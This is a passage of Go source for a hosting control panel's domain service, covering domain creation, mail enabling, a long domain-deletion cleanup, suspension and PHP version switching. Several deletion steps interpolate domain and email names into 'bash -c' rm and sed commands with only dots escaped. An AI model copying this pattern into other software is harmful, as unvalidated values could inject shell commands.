		// Note: nginx upgrade to SSL is now handled inside SSLService.IssueLetsEncrypt()
	}

	// 7. DKIM safety net. setupMailServer / SetupSubdomainMail should
	// already have wired the Postfix vhost entry, Dovecot config, DNS
	// MX/SPF/DMARC records and DKIM keys for most creates, but a
	// transfer import or a race with dns-service unavailability could
	// leave /etc/opendkim/signing.table missing the new domain — in
	// which case outbound mail would go unsigned and Gmail would
	// reject it. EnsureDKIMForDomain is idempotent and cheap; calling
	// it here closes the gap without duplicating work when the DNS
	// path already populated the tables.
	//
	// 3.1.89 — STOPPED auto-creating admin@<domain> mailbox on every
	// domain create. The full mail server is still provisioned (DKIM
	// keys, Postfix vhost, Dovecot, MX/SPF/DMARC DNS records — all
	// unaffected by this change), but the operator now decides who
	// gets the first mailbox via the Email page or the
	// `email:write` external API endpoint. Rationale: many operators
	// create domains for static sites / Deploy Software apps that
	// will never send or receive mail — auto-provisioning a 1024 MB
	// admin@ mailbox + leaking a one-shot password to the create
	// response was wasted disk + a credential the operator had to
	// either save or revoke. Mail-only customers still get the same
	// flow, they just create their admin@ mailbox in one explicit
	// click after Add Domain.
	// Only when this domain actually has mail — a web-only domain/subdomain
	// (mail off) must not get DKIM keys/tables wired (v3.1.296).
	if s.email != nil && domainHasMail {
		s.email.EnsureDKIMForDomain(ctx, req.Domain)
	}
	// AdminMailboxPassword stays as a transient field on the Domain
	// model for backwards compatibility but is now always empty —
	// frontend consumers that watched for it (the bulk-upload result
	// table, the Add Domain modal's "Save these credentials" prompt)
	// already gate on `if adminMailboxPassword` and gracefully omit
	// the section, so no UI changes are required.
	var adminPass string

	// 8. Auto-create root FTP account (non-deletable)
	ftpUser := req.User + "_" + strings.ReplaceAll(req.Domain, ".", "_")
	ftpPass := generateRandomPassword(16)
	ftpHome := fmt.Sprintf("/home/%s/domains/%s/public_html", req.User, req.Domain)
	if ftpErr := agent.CreateFTPAccount(ctx, ftpUser, ftpPass, ftpHome); ftpErr != nil {
		fmt.Fprintf(os.Stderr, "warning: failed to create FTP account for %s: %v\n", req.Domain, ftpErr)
	} else {
		ftpCol := s.db.Collection(database.ColFTPAccounts)
		ftpCol.InsertOne(ctx, models.FTPAccount{
			Username: ftpUser,
			Domain:   req.Domain,
			HomeDir:  ftpHome,
			// Stamp the owner so tenant scoping + user-delete cleanup (which
			// query ftp_accounts by "user") match this row. Before v3.1.287
			// this was left empty and the root account leaked on user delete.
			User:      req.User,
			IsRoot:    true,
			CreatedAt: now,
			UpdatedAt: now,
		})
	}

	// 9. Best-effort preflight enrichment. Stamps resolved DNS / IP /
	// domain-type AND whois (registrar / registered / expires /
	// nameservers) onto the just-inserted record so the Domains page
	// + the registrar-expiry widget are populated without a manual
	// "Refresh whois" click.
	//
	// Pre-3.1.16 the whois fields the preflight gathered were
	// THROWN AWAY here — only domain_type / ip_matches_server / etc
	// were stamped. Operators who left the registrar fields blank in
	// the Add Domain form (the common case) ended up with rows that
	// had no expiry tracking and never showed up in the dashboard's
	// "expiring soon" widget until the next manual refresh. Now the
	// whois data lands automatically on every create entry point —
	// single Add Domain modal, programmatic API, AND bulk upload —
	// because all three route through this Create flow.
	//
	// Operator-provided values still WIN over whois (the form's
	// registrar/dates aren't overwritten when populated). Whois only
	// fills the blanks so a manual override can't be silently
	// clobbered by a registrar-side typo.
	//
	// Failures are swallowed — a brand-new domain often hasn't
	// propagated DNS yet and we don't want to fail the create.
	if pf := s.RunPreflight(ctx, req.Domain); pf != nil {
		set := bson.M{
			"domain_type":       pf.DomainType,
			"ip_matches_server": pf.IPMatchesServer,
			"last_checked_at":   pf.CheckedAt,
			"updated_at":        time.Now(),
		}
		if len(pf.ResolvedIPs) > 0 {
			set["resolved_ip"] = pf.ResolvedIPs[0]
		}
		if len(pf.Nameservers) > 0 && len(domain.Nameservers) == 0 {
			set["nameservers"] = pf.Nameservers
		}
		// Whois fill-in: only when the operator's form left the field
		// blank. Pre-flight's whois fields are already YYYY-MM-DD-
		// normalised by parseFlexibleDate, so the date strings round-
		// trip cleanly through the Domain document.
		whoisStamped := false
		if domain.Registrar == "" && pf.Registrar != "" {
			set["registrar"] = pf.Registrar
			domain.Registrar = pf.Registrar
			whoisStamped = true
		}
		if domain.RegisteredOn == nil && pf.RegisteredOn != "" {
			if t := parseFlexibleDate(pf.RegisteredOn); t != nil {
				set["registered_on"] = *t
				domain.RegisteredOn = t
				whoisStamped = true
			}
		}
		if domain.ExpiresOn == nil && pf.ExpiresOn != "" {
			if t := parseFlexibleDate(pf.ExpiresOn); t != nil {
				set["expires_on"] = *t
				domain.ExpiresOn = t
				whoisStamped = true
			}
		}
		if whoisStamped {
			now := time.Now()
			set["whois_synced_at"] = now
			domain.WhoisSyncedAt = &now
		}
		col.UpdateByID(ctx, domain.ID, bson.M{"$set": set})
		// Reflect on the in-memory copy so the response carries the new
		// fields without an extra round-trip.
		domain.DomainType = pf.DomainType
		domain.IPMatchesServer = pf.IPMatchesServer
		domain.LastCheckedAt = &pf.CheckedAt
		if len(pf.ResolvedIPs) > 0 {
			domain.ResolvedIP = pf.ResolvedIPs[0]
		}
		if len(pf.Nameservers) > 0 && len(domain.Nameservers) == 0 {
			domain.Nameservers = pf.Nameservers
		}
	}

	// Stamp the in-memory-only fields so the caller (single handler,
	// bulk-upload row, programmatic API) sees them in the create
	// response. Both fields are bson:"-" so they never persist to
	// Mongo — fetching the domain by id later returns it without
	// these (which is correct: SetupWarnings is a one-shot status
	// from THIS create, AdminMailboxPassword is the auto-generated
	// secret that the operator should save to a vault now).
	domain.SetupWarnings = setupWarnings
	domain.AdminMailboxPassword = adminPass

	// DNS provider selection (per-request, chosen on every add path). Resolve the
	// caller's dns_provider — explicit "cloudflare"/"powerdns", else the operator's
	// global default, else PowerDNS. A SUBDOMAIN, however, INHERITS its parent
	// zone's provider: its records live in the parent zone, so the parent's nature
	// overrides whatever was requested for the subdomain. When the effective
	// provider is "cloudflare", connect the target zone (the parent for a subdomain,
	// or the domain itself for a primary) to Cloudflare + sync in the background
	// (fire-and-forget; never blocks or fails the create). The callback still
	// verifies Cloudflare is enabled/configured and not disabled for this domain,
	// so a "cloudflare" choice on a panel without Cloudflare simply stays on
	// PowerDNS. "powerdns" keeps the zone on PowerDNS and never connects.
	effectiveProvider := s.resolveDNSProvider(req.DNSProvider)
	zoneTarget := req.Domain
	isSubdomain := false
	if p := findParentDomain(ctx, s.db, req.Domain); p != "" {
		zoneTarget = p
		isSubdomain = true
		effectiveProvider = s.zoneProvider(ctx, p) // subdomain follows the parent zone
	}
	if effectiveProvider == DNSProviderCloudflare {
		// Stamp the create-time orange-cloud choice on the (primary) zone before
		// the connect fires, so the background sync proxies (or not) accordingly.
		// A subdomain inherits the parent zone's proxy — never overrides it.
		if !isSubdomain && strings.TrimSpace(req.CFProxy) != "" {
			mode := models.NormalizeProxyMode(req.CFProxy)
			s.db.Collection(database.ColDNSZones).UpdateOne(ctx,
				bson.M{"domain": strings.ToLower(strings.TrimSpace(zoneTarget))},
				bson.M{"$set": bson.M{"proxy_mode": mode, "updated_at": time.Now()}})
		}
		if s.cloudflareAutoConnect != nil && !req.SkipCloudflare {
			go s.cloudflareAutoConnect(zoneTarget)
		}
	} else if s.cloudflareDetect != nil && !req.SkipCloudflare {
		// The zone is the panel's own, but the domain may really be served from
		// Cloudflare: then nothing written here would reach the internet.
		go s.cloudflareDetect(zoneTarget)
	}

	return &domain, nil
}

// EnableMail sets up mail (MX/SPF/DKIM/DMARC + Postfix/OpenDKIM) for an existing
// domain that doesn't have it yet — the post-create action for a subdomain that
// was added web-only. Idempotent. For a subdomain it wires mail into the parent
// zone; for a primary it (re-)runs the full setup as a heal. Flips the persisted
// Domain.Mail flag so the UI + migration reflect the new state.
func (s *DomainService) EnableMail(ctx context.Context, id string) (*models.Domain, error) {
	// GetByID applies the caller's tenant scope (a vendor can't enable mail on
	// another tenant's domain by guessing its id); enableMailFor re-checks too.
	d, err := s.GetByID(ctx, id)
	if err != nil {
		return nil, fmt.Errorf("domain not found")
	}
	return s.enableMailFor(ctx, d)
}

// BulkEnableMail turns mail ON for every domain id in the batch, one at a time,
// collecting a per-domain result so the UI can render success/failure inline
// (mirrors the bulk-SSL shape). Tenant scope is enforced per domain via
// EnableMail → GetByID, so a vendor's bulk call only touches their own domains;
// a domain they don't own simply fails its row rather than aborting the batch.
func (s *DomainService) BulkEnableMail(ctx context.Context, ids []string) *models.BulkMailResponse {
	resp := &models.BulkMailResponse{Total: len(ids), Items: make([]models.BulkMailItem, 0, len(ids))}
	for _, id := range ids {
		d, err := s.EnableMail(ctx, id)
		item := models.BulkMailItem{}
		if err != nil {
			item.Domain = id // best-effort label when the lookup itself failed
			item.Success = false
			item.Error = err.Error()
			resp.Failed++
		} else {
			item.Domain = d.Domain
			item.Success = true
			resp.Success++
		}
		resp.Items = append(resp.Items, item)
	}
	return resp
}

// BulkEnableMailByName is BulkEnableMail keyed by domain name — the external-API
// shape. Ownership is enforced per domain in enableMailFor (caller scope).
func (s *DomainService) BulkEnableMailByName(ctx context.Context, domains []string) *models.BulkMailResponse {
	resp := &models.BulkMailResponse{Total: len(domains), Items: make([]models.BulkMailItem, 0, len(domains))}
	for _, name := range domains {
		item := models.BulkMailItem{Domain: strings.ToLower(strings.TrimSpace(name))}
		if _, err := s.EnableMailByDomain(ctx, name); err != nil {
			item.Success = false
			item.Error = err.Error()
			resp.Failed++
		} else {
			item.Success = true
			resp.Success++
		}
		resp.Items = append(resp.Items, item)
	}
	return resp
}

// EnableMailByDomain is EnableMail keyed by domain name — used by the external
// API where callers address a domain by name, not id.
func (s *DomainService) EnableMailByDomain(ctx context.Context, domain string) (*models.Domain, error) {
	domain = strings.ToLower(strings.TrimSpace(domain))
	var d models.Domain
	if err := s.db.Collection(database.ColDomains).FindOne(ctx, bson.M{"domain": domain}).Decode(&d); err != nil {
		return nil, fmt.Errorf("domain not found")
	}
	return s.enableMailFor(ctx, &d)
}

func (s *DomainService) enableMailFor(ctx context.Context, d *models.Domain) (*models.Domain, error) {
	// Multi-tenant: a vendor can only enable mail on their own domains. This is
	// the single choke point every enable path funnels through (UI single, UI
	// bulk, external-API single, external-API bulk), so the check lives here once
	// rather than at each caller. vendor_owner / is_super_admin bypass via AssertOwns.
	if scope := GetCallerScope(ctx); scope != nil {
		if err := scope.AssertOwns(ctx, s.db, d.User); err != nil {
			return nil, fmt.Errorf("domain not found")
		}
	}
	if s.dns == nil {
		return nil, fmt.Errorf("DNS service is not available")
	}
	serverIP := s.cfg.ServerIP
	parent := findParentDomain(ctx, s.db, d.Domain)
	// Decide which mail-setup path applies by whether the panel is authoritative:
	//   - panel-managed subdomain (parent zone here) → SetupSubdomainMail
	//   - primary with its own PowerDNS zone        → EnsurePrimaryMail
	//   - neither (DNS lives elsewhere — Cloudflare / registrar / another host) →
	//     wire mail LOCALLY only (Postfix + OpenDKIM) and let the operator publish
	//     the records from MailDNSSetup at their real DNS provider. Without this
	//     fallback, Enable-Mail errored "no DNS zone" and — with the v3.1.298
	//     mail-off guard — an external-DNS domain could never get a mailbox.
	switch {
	case parent != "" && s.dns.zoneExists(ctx, parent):
		subPart := strings.TrimSuffix(d.Domain, "."+parent)
		if err := s.dns.SetupSubdomainMail(ctx, subPart, parent, serverIP); err != nil {
			return nil, fmt.Errorf("subdomain mail setup failed: %w", err)
		}
	case parent == "" && s.dns.zoneExists(ctx, d.Domain):
		if err := s.dns.EnsurePrimaryMail(ctx, d.Domain, serverIP); err != nil {
			return nil, fmt.Errorf("mail setup failed: %w", err)
		}
	default:
		if s.email == nil {
			return nil, fmt.Errorf("mail setup failed: no DNS zone for %q and email service unavailable", d.Domain)
		}
		if err := s.email.RegisterLocalMailDomain(ctx, d.Domain); err != nil {
			return nil, fmt.Errorf("mail setup failed: %w", err)
		}
	}
	s.db.Collection(database.ColDomains).UpdateByID(ctx, d.ID,
		bson.M{"$set": bson.M{"mail": true, "updated_at": time.Now()}})
	d.Mail = true
	return d, nil
}

// CheckNameserverDelegation returns the PowerDNS nameserver delegation status for
// a domain — what the panel's nameservers are vs what the domain is actually
// delegated to right now (mail/DNS spec point 8). Thin pass-through to the DNS
// service so the handler can keep addressing domains through DomainService.
func (s *DomainService) CheckNameserverDelegation(ctx context.Context, domain string) (*PowerDNSNameserverStatus, error) {
	if s.dns == nil {
		return nil, fmt.Errorf("DNS service is not available")
	}
	return s.dns.CheckPowerDNSNameservers(ctx, domain)
}

// AuditNameserverDelegation returns every PowerDNS-managed domain that is NOT
// delegated to the panel's configured nameservers — the data behind the "check
// & upgrade nameservers" notice.
func (s *DomainService) AuditNameserverDelegation(ctx context.Context) ([]PowerDNSNameserverStatus, error) {
	if s.dns == nil {
		return nil, fmt.Errorf("DNS service is not available")
	}
	return s.dns.AuditPowerDNSNameservers(ctx)
}

func (s *DomainService) Update(ctx context.Context, id string, updates map[string]interface{}) (*models.Domain, error) {
	oid, err := primitive.ObjectIDFromHex(id)
	if err != nil {
		return nil, fmt.Errorf("invalid domain ID")
	}

	// Only allow safe fields to be updated
	allowed := map[string]bool{
		"disk_quota_mb": true, "bandwidth_limit_gb": true,
		"max_databases": true, "max_email_accounts": true,
		"max_subdomains": true, "max_apps": true,
		"environment": true,
	}
	setFields := bson.M{"updated_at": time.Now()}
	for k, v := range updates {
		if !allowed[k] {
			continue
		}
		// Environment is the one free-text field here — clamp it to the
		// known tier set so an inline-edit PUT can't persist a typo.
		if k == "environment" {
			env, _ := v.(string)
			setFields[k] = NormalizeDomainEnvironment(env)
			continue
		}
		setFields[k] = v
	}

	col := s.db.Collection(database.ColDomains)
	opts := options.FindOneAndUpdate().SetReturnDocument(options.After)
	var domain models.Domain
	err = col.FindOneAndUpdate(ctx, bson.M{"_id": oid}, bson.M{"$set": setFields}, opts).Decode(&domain)
	if err != nil {
		return nil, err
	}
	return &domain, nil
}

func (s *DomainService) Delete(ctx context.Context, id string) error {
	domain, err := s.GetByID(ctx, id)
	if err != nil {
		return fmt.Errorf("domain not found: %w", err)
	}

	// 1. Fully remove the nginx vhost. We previously wrote a "site not
	// deployed" placeholder vhost here so nginx wouldn't fall through to
	// a different domain's server block on alphabetical order and emit
	// CERT_COMMON_NAME_INVALID in the browser — but the placeholder also
	// kept `server_name <domain>;` on disk, which leaked the domain back
	// into transfer Discover and re-imported it on the destination
	// (the user's "deleted domain reappears after transfer" report).
	//
	// Removing the vhost wins on net: cleaner state, no ghost in the
	// transfer wizard, and visitors hitting a deleted domain just land
	// on nginx's catch-all default — which is the correct outcome for
	// "this domain was deleted." Operators who want a custom 410 page
	// for deleted domains can configure the default vhost once, server-
	// wide, instead of leaving per-domain placeholder shells behind.
	agent.DeleteVhost(ctx, domain.Domain)

	// 2. Remove PHP-FPM pool config and socket for all PHP versions
	agent.DeletePHPPool(ctx, domain.Domain)
	agent.RunCommand(ctx, "bash", "-c", fmt.Sprintf("rm -f /run/php/*-fpm-%s.sock", domain.Domain))

	// 3. PRESERVE the domain's public_html (and everything below it). We
	// used to `rm -rf /home/<user>/domains/<domain>`, which silently
	// destroyed every byte the operator had uploaded — a real data-loss
	// risk on an accidental Delete click. The directory now stays so the
	// operator can recover the site or re-create the domain at the same
	// hostname without losing files. File Manager is the explicit way
	// to remove them when they're sure.

	// 4. Delete DNS: remove subdomain records from parent zone, or delete full zone
	if s.dns != nil {
		parentDomain := findParentDomain(ctx, s.db, domain.Domain)
		if parentDomain != "" {
			// Subdomain: clean up EVERY record SetupSubdomainMail +
			// the create flow wrote into the parent zone for this
			// label.  Pre-3.0.41 only the A + www CNAME were
			// removed; MX, SPF (TXT), DMARC (TXT _dmarc.<sub>), and
			// the optional standalone DKIM TXT
			// (mail._domainkey.<sub>) all stayed orphaned. After
			// re-creating the same subdomain, you'd see duplicate
			// entries in the WHM DNS Records page — and stale SPF
			// pointed at an old IP after a server move.
			//
			// We match by EXACT name only (subPart, www.subPart,
			// _dmarc.subPart, mail._domainkey.subPart) — a regex
			// over "starts with subPart" would over-delete and
			// nuke records belonging to deeper subdomains
			// (e.g. deleting `users.example.com` should NOT
			// remove the `api.users.example.com` A record).
			subPart := strings.TrimSuffix(domain.Domain, "."+parentDomain)
			subPartTargets := map[string]bool{
				subPart:                      true,
				"www." + subPart:             true,
				"cname." + subPart:           true,
				"_dmarc." + subPart:          true,
				"mail._domainkey." + subPart: true,
			}
			records, _ := s.dns.ListRecords(ctx, parentDomain)
			for _, r := range records {
				if subPartTargets[r.Name] {
					s.dns.DeleteRecord(ctx, parentDomain, r.ID.Hex())
				}
			}
		} else {
			// Primary domain: delete full zone (removes all DNS records)
			s.dns.DeleteZone(ctx, domain.Domain)
		}
		// Also delete zone records from DB in case zone deletion missed them
		s.db.Collection(database.ColDNSRecords).DeleteMany(ctx, bson.M{"zone_id": bson.M{
			"$in": s.getZoneIDs(ctx, domain.Domain),
		}})
		s.db.Collection(database.ColDNSZones).DeleteMany(ctx, bson.M{"domain": domain.Domain})
	}

	// 5. Remove SSL certificate — DB row AND on-disk artifacts. We
	// previously preserved /etc/letsencrypt/{live,archive,renewal}/<d>
	// to avoid Let's Encrypt's "5 duplicate certs / week" rate limit
	// on re-create, but that left the destination's transfer
	// rediscovery flow able to detect the domain via cert files and
	// re-import it. Aligning Delete with the user's stated intent —
	// "fully remove from server, keep only files and folders" — means
	// the cert files go too. The rate-limit risk is real but narrow:
	// it only kicks in if you delete and re-create the same domain
	// 5+ times within a week, which doesn't happen in normal
	// operation. Operators who hit that case can use a manual
	// `certbot certificates` import or wait out the window.
	agent.RunCommand(ctx, "bash", "-c", fmt.Sprintf(
		"rm -rf /etc/letsencrypt/live/%s /etc/letsencrypt/archive/%s /etc/letsencrypt/renewal/%s.conf /etc/ssl/custom/%s",
		domain.Domain, domain.Domain, domain.Domain, domain.Domain))
	s.db.Collection(database.ColSSLCerts).DeleteMany(ctx, bson.M{"domain": domain.Domain})

	// 6. Delete ALL email data: mailboxes, forwarders, autoresponders (system + DB)
	var mailboxes []models.Mailbox
	mailCursor, _ := s.db.Collection(database.ColMailboxes).Find(ctx, bson.M{"domain": domain.Domain})
	if mailCursor != nil {
		mailCursor.All(ctx, &mailboxes)
		mailCursor.Close(ctx)
	}
	for _, mb := range mailboxes {
		escapedEmail := strings.ReplaceAll(mb.Email, ".", "\\.")
		// Remove from Dovecot users file
		agent.RunCommand(ctx, "bash", "-c", fmt.Sprintf("sed -i '/^%s:/d' /etc/dovecot/users", escapedEmail))
		// Remove from Postfix virtual_mailboxes
		agent.RunCommand(ctx, "bash", "-c", fmt.Sprintf("sed -i '/^%s /d' /etc/postfix/virtual_mailboxes", escapedEmail))
	}

	// Remove email forwarders from Postfix virtual_alias_maps
	var forwarders []models.EmailForwarder
	fwdCursor, _ := s.db.Collection(database.ColForwarders).Find(ctx, bson.M{"domain": domain.Domain})
	if fwdCursor != nil {
		fwdCursor.All(ctx, &forwarders)
		fwdCursor.Close(ctx)
	}
	for _, fwd := range forwarders {
		escapedSource := strings.ReplaceAll(fwd.Source, ".", "\\.")
		agent.RunCommand(ctx, "bash", "-c", fmt.Sprintf("sed -i '/^%s /d' /etc/postfix/virtual_alias_maps", escapedSource))
	}
	agent.RunCommand(ctx, "bash", "-c", "postmap /etc/postfix/virtual_alias_maps 2>/dev/null")

	// PRESERVE the on-disk mail store at /home/<user>/mail/<domain>.
	// Auto-deleting every message when a domain is dropped destroys
	// compliance-relevant data and is irreversible. The postfix /
	// dovecot maps above are trimmed so new mail for the domain is
	// rejected, but existing Maildirs stay. If the operator later
	// recreates the domain, existing mailboxes reappear.
	// Rebuild postfix maps
	agent.RunCommand(ctx, "bash", "-c", "postmap /etc/postfix/virtual_mailboxes 2>/dev/null")
	// Remove domain from virtual_domains
	escapedDomain := strings.ReplaceAll(domain.Domain, ".", "\\.")
	agent.RunCommand(ctx, "bash", "-c", fmt.Sprintf("sed -i '/^%s$/d' /etc/postfix/virtual_domains 2>/dev/null", escapedDomain))
	agent.RunCommand(ctx, "bash", "-c", "postmap /etc/postfix/virtual_domains 2>/dev/null")

	// 7. Unregister the domain from OpenDKIM's config tables AND remove
	// the keypair under /etc/opendkim/keys/<domain>. Previously the
	// keypair was preserved so re-creating the domain could reuse the
	// existing DNS TXT selector without republishing — but that left
	// panel-managed crypto material on disk after a delete the
	// operator explicitly intended as a full wipe, and contributed to
	// the "deleted domain reappears" leak surface area. Aligning with
	// the user's "fully remove, keep only files and folders" rule:
	// the DKIM keys go. Re-creating the domain mints a fresh selector,
	// which the DNS-zone create flow publishes automatically.
	agent.RunCommand(ctx, "bash", "-c", fmt.Sprintf("sed -i '/%s/d' /etc/opendkim/signing.table 2>/dev/null", escapedDomain))
	agent.RunCommand(ctx, "bash", "-c", fmt.Sprintf("sed -i '/%s/d' /etc/opendkim/key.table 2>/dev/null", escapedDomain))
	agent.RunCommand(ctx, "bash", "-c", fmt.Sprintf("sed -i '/^%s$/d' /etc/opendkim/trusted.hosts 2>/dev/null", escapedDomain))
	agent.RunCommand(ctx, "rm", "-rf", fmt.Sprintf("/etc/opendkim/keys/%s", domain.Domain))
	agent.RunCommand(ctx, "systemctl", "reload", "opendkim")

	// Reload postfix after all email/DKIM cleanup
	agent.RunCommand(ctx, "systemctl", "reload", "postfix")

	// Delete all email DB records
	s.db.Collection(database.ColMailboxes).DeleteMany(ctx, bson.M{"domain": domain.Domain})
	s.db.Collection(database.ColForwarders).DeleteMany(ctx, bson.M{"domain": domain.Domain})
	s.db.Collection(database.ColAutoresponders).DeleteMany(ctx, bson.M{"domain": domain.Domain})

	// 8. Delete FTP accounts (from system + DB)
	var ftpAccounts []models.FTPAccount
	ftpCursor, _ := s.db.Collection(database.ColFTPAccounts).Find(ctx, bson.M{"domain": domain.Domain})
	if ftpCursor != nil {
		ftpCursor.All(ctx, &ftpAccounts)
		ftpCursor.Close(ctx)
	}
	for _, ftp := range ftpAccounts {
		agent.DeleteFTPAccount(ctx, ftp.Username)
	}
	s.db.Collection(database.ColFTPAccounts).DeleteMany(ctx, bson.M{"domain": domain.Domain})

	// 9. Delete subdomains, aliases, redirects
	s.db.Collection(database.ColSubdomains).DeleteMany(ctx, bson.M{"domain_id": domain.ID})
	s.db.Collection(database.ColAliases).DeleteMany(ctx, bson.M{"domain_id": domain.ID})
	s.db.Collection(database.ColRedirects).DeleteMany(ctx, bson.M{"domain_id": domain.ID})

	// 10. Delete apps and deployments
	s.db.Collection(database.ColApps).DeleteMany(ctx, bson.M{"domain": domain.Domain})
	s.db.Collection(database.ColDeployments).DeleteMany(ctx, bson.M{"domain": domain.Domain})

	// 10b. Detach this domain from any Deploy Software project_service that
	// references it — WITHOUT deleting the project (the operator may still
	// run it on another domain). This closes the "deleted domain reappears
	// after migration" leak: a project_service row whose primary_domain /
	// alias_domains still names a now-deleted domain is the exact reference
	// the transfer's materializeReferencedDomains step re-inflates into a
	// fresh domain row on the destination. It also stops
	// lookupProjectServiceByDomain (SSL issue + vhost dispatch) from later
	// matching the stale binding and rebuilding a reverse-proxy vhost to a
	// dead upstream if the domain is re-added. The project + service rows
	// survive; they just stop claiming this hostname.
	psNow := time.Now()
	psCol := s.db.Collection(database.ColProjectServices)
	psCol.UpdateMany(ctx,
		bson.M{"alias_domains": domain.Domain},
		bson.M{"$pull": bson.M{"alias_domains": domain.Domain}, "$set": bson.M{"updated_at": psNow}})
	psCol.UpdateMany(ctx,
		bson.M{"primary_domain": domain.Domain},
		bson.M{"$set": bson.M{"primary_domain": "", "updated_at": psNow}})

	// 11. Delete databases and database users
	s.db.Collection(database.ColDatabases).DeleteMany(ctx, bson.M{"domain": domain.Domain})
	s.db.Collection(database.ColDBUsers).DeleteMany(ctx, bson.M{"domain": domain.Domain})

	// 12. Delete WordPress installs
	s.db.Collection(database.ColWordPress).DeleteMany(ctx, bson.M{"domain": domain.Domain})

	// 13. Delete cron jobs
	s.db.Collection(database.ColCronJobs).DeleteMany(ctx, bson.M{"domain": domain.Domain})

	// 14. Delete backups and backup schedules
	s.db.Collection(database.ColBackups).DeleteMany(ctx, bson.M{"domain": domain.Domain})
	s.db.Collection(database.ColBackupSchedules).DeleteMany(ctx, bson.M{"domain": domain.Domain})

	// 15. PRESERVE nginx access/error logs under /var/log/nginx/. They
	// are useful for post-incident forensics even after the domain is
	// gone, and they'll rotate out of existence on their own via the
	// standard logrotate config. Deleting them on every Delete kills
	// any audit trail the sysadmin might need.

	// 16. Final nginx reload to ensure clean state
	agent.RunCommand(ctx, "bash", "-c", "nginx -t 2>/dev/null && systemctl reload nginx 2>/dev/null")

	// 17. Delete the domain record itself
	col := s.db.Collection(database.ColDomains)
	_, err = col.DeleteOne(ctx, bson.M{"_id": domain.ID})

	// Outbound webhook fan-out — emit AFTER the row is gone so a vendor
	// integration can reconcile against the panel state and find the
	// record already deleted. Fire-and-forget; errors are logged in the
	// dispatcher.
	EmitEvent(ctx, "domain.deleted", LookupTenantIDForUsername(ctx, s.db, domain.User), map[string]any{
		"id":     domain.ID.Hex(),
		"domain": domain.Domain,
		"user":   domain.User,
	})
	return err
}

// getZoneIDs returns all DNS zone IDs for a domain (used for cleanup)
func (s *DomainService) getZoneIDs(ctx context.Context, domain string) []primitive.ObjectID {
	var zones []struct {
		ID primitive.ObjectID `bson:"_id"`
	}
	cursor, err := s.db.Collection(database.ColDNSZones).Find(ctx, bson.M{"domain": domain})
	if err != nil {
		return nil
	}
	defer cursor.Close(ctx)
	cursor.All(ctx, &zones)
	ids := make([]primitive.ObjectID, len(zones))
	for i, z := range zones {
		ids[i] = z.ID
	}
	return ids
}

// Suspend disables a domain by removing its nginx symlink and marking it
// `suspended` in mongo. Linked apps / project_services are detected and
// surfaced in the error so the operator can't accidentally break a running
// Deploy Software project that depends on the domain — suspending a
// project's primary domain drops its :80/:443 routing, the project's
// upstream port keeps answering but nginx returns 404 / catch-all, and
// from the user's side "Deploy Software and service not to link with
// domain" — which is exactly the confusing shape of the original bug
// report. Force via force=true to suspend anyway (still disables
// everything; caller acknowledged the consequence).
func (s *DomainService) Suspend(ctx context.Context, id string, force bool) error {
	domain, err := s.GetByID(ctx, id)
	if err != nil {
		return fmt.Errorf("domain not found: %w", err)
	}

	if !force {
		// Apps whose .domain matches, OR project_services whose
		// primary_domain OR alias_domains contain this domain.
		var blockers []string
		appCur, _ := s.db.Collection(database.ColApps).Find(ctx, bson.M{"domain": domain.Domain})
		if appCur != nil {
			var apps []models.App
			appCur.All(ctx, &apps)
			appCur.Close(ctx)
			for _, a := range apps {
				blockers = append(blockers, fmt.Sprintf("app %q", a.Name))
			}
		}
		svcCur, _ := s.db.Collection(database.ColProjectServices).Find(ctx, bson.M{
			"$or": []bson.M{
				{"primary_domain": domain.Domain},
				{"alias_domains": domain.Domain},
			},
		})
		if svcCur != nil {
			var svcs []models.ProjectService
			svcCur.All(ctx, &svcs)
			svcCur.Close(ctx)
			for _, sv := range svcs {
				blockers = append(blockers, fmt.Sprintf("project service %q", sv.Name))
			}
		}
		if len(blockers) > 0 {
			return fmt.Errorf("cannot suspend %s: still used by %s (stop or remove those first, or pass force=true)",
				domain.Domain, strings.Join(blockers, ", "))
		}
	}

	// Remove nginx sites-enabled symlink to disable the domain
	agent.RunCommand(ctx, "rm", "-f", fmt.Sprintf("/etc/nginx/sites-enabled/%s", domain.Domain))
	agent.ReloadNginx(ctx)

	col := s.db.Collection(database.ColDomains)
	_, err = col.UpdateOne(ctx, bson.M{"_id": domain.ID}, bson.M{
		"$set": bson.M{"status": "suspended", "updated_at": time.Now()},
	})
	return err
}

func (s *DomainService) Unsuspend(ctx context.Context, id string) error {
	domain, err := s.GetByID(ctx, id)
	if err != nil {
		return fmt.Errorf("domain not found: %w", err)
	}

	// Re-enable nginx vhost
	src := fmt.Sprintf("/etc/nginx/sites-available/%s", domain.Domain)
	dst := fmt.Sprintf("/etc/nginx/sites-enabled/%s", domain.Domain)
	agent.RunCommand(ctx, "ln", "-sf", src, dst)
	agent.ReloadNginx(ctx)

	col := s.db.Collection(database.ColDomains)
	_, err = col.UpdateOne(ctx, bson.M{"_id": domain.ID}, bson.M{
		"$set": bson.M{"status": "active", "updated_at": time.Now()},
	})
	return err
}

func (s *DomainService) SwitchPHP(ctx context.Context, id string, phpVersion string) error {
	domain, err := s.GetByID(ctx, id)
	if err != nil {
		return fmt.Errorf("domain not found: %w", err)
	}

	// Switch PHP pool (pool named after domain, runs as user)
	if err := agent.SwitchPHPVersion(ctx, domain.Domain, domain.User, domain.PHPVersion, phpVersion); err != nil {
		return fmt.Errorf("failed to switch PHP version: %w", err)
	}

	// Recreate vhost with new PHP version — use SSL template if SSL is
	// active. 3.1.83 — preserve domain.DocumentRoot through the rewrite
	// so switching PHP no longer silently resets a custom docroot
	// (Laravel /public, Next.js /out etc.) back to the default
	// /public_html path. Pre-fix, an operator who pinned a docroot then
	// changed PHP would lose the override without a warning.
	vhostCfg := &agent.VhostConfig{
		Domain:       domain.Domain,
		User:         domain.User,
		PHPVersion:   phpVersion,
		DocumentRoot: domain.DocumentRoot,
	}
	if domain.SSLActive {
		agent.CreateVhostWithSSL(ctx, vhostCfg)
	} else {
		agent.CreateVhost(ctx, vhostCfg)
	}

	col := s.db.Collection(database.ColDomains)
	_, err = col.UpdateOne(ctx, bson.M{"_id": domain.ID}, bson.M{
		"$set": bson.M{"php_version": phpVersion, "updated_at": time.Now()},
	})
	return err
}

// SetDocumentRoot changes the nginx `root` directive for a domain in
// place. Empty string resets the docroot to the cPanel-default
// /home/<user>/domains/<domain>/public_html. Non-empty must be an
// absolute path — the agent enforces that nginx itself accepts it on
// reload, so a typo (wrong path, no directory) fails the change
// without leaving the domain in a broken state.
//
// Rewrites HTTP or SSL vhost depending on Domain.SSLActive, reloads
// nginx, then persists the new value to mongo. On nginx-reload
